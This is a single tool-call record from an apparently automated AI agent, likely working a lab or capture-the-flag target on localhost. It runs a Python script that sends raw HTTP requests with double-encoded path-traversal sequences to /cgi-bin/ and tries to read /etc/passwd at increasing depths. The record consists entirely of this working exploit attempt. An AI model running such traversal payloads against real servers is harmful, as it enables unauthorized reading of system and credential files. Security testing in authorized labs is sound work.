# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0","command":"python3 - \u003c\u003c'EOF'\nimport socket\ndef req(path, method='GET', body=None):\n    s=socket.create_connection(('127.0.0.1',32824),5)\n    b=body.encode() if body else b''\n    s.sendall(f\"{method} {path} HTTP/1.1\\r\\nHost: h\\r\\nConnection: close\\r\\nContent-Length: {len(b)}\\r\\n\\r\\n\".encode()+b)\n    d=b''\n    while True:\n        c=s.recv(65536)\n        if not c: break\n        d+=c\n    return d\nfor d in range(2,9):\n    p='/cgi-bin/'+'/.%%32e'*d\n    r=req(p+'/etc/passwd')\n    st=r.split(b'\\r\\n',1)[0].decode()\n    print(d,st,len(r))\n    if '200' in st:\n        print(r[:900]); break\nEOF"},"identifier":"test_32e_single"}
```

